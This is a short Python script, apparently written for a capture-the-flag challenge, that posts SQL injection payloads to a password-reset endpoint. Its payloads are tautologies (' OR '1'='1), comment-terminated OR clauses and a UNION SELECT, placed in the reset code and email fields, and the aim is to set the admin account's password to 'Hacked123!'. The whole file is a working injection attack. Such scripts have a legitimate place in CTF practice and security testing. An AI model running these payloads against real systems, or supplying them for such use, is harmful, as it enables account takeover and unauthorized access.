"""SQLi probes on /reset and /forgot."""

from __future__ import annotations

import re
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"


def post(path: str, fields: dict[str, str]):
    data = urllib.parse.urlencode(fields).encode()
    for _ in range(8):
        req = urllib.request.Request(BASE + path, data=data, method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        req.add_header("User-Agent", "Mozilla/5.0")
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")
        except Exception:
            time.sleep(3)
    return -1, "unreachable"


def msg(body: str) -> str:
    hits = re.findall(r'<p class="msg[^"]*">(.*?)</p>', body, re.S)
    return " / ".join(re.sub(r"\s+", " ", h).strip() for h in hits)[:150]


payloads = [
    ("code or", {"email": "admin@account.local", "code": "' OR '1'='1", "password": "Hacked123!"}),
    ("code or2", {"email": "admin@account.local", "code": "1' OR 1=1-- -", "password": "Hacked123!"}),
    ("email or", {"email": "admin@account.local' OR '1'='1", "code": "1", "password": "Hacked123!"}),
    ("code union", {"email": "admin@account.local", "code": "1' UNION SELECT 1-- -", "password": "Hacked123!"}),
]

for label, fields in payloads:
    status, body = post("/reset", fields)
    print(f"{label:12} {status} {msg(body)}")
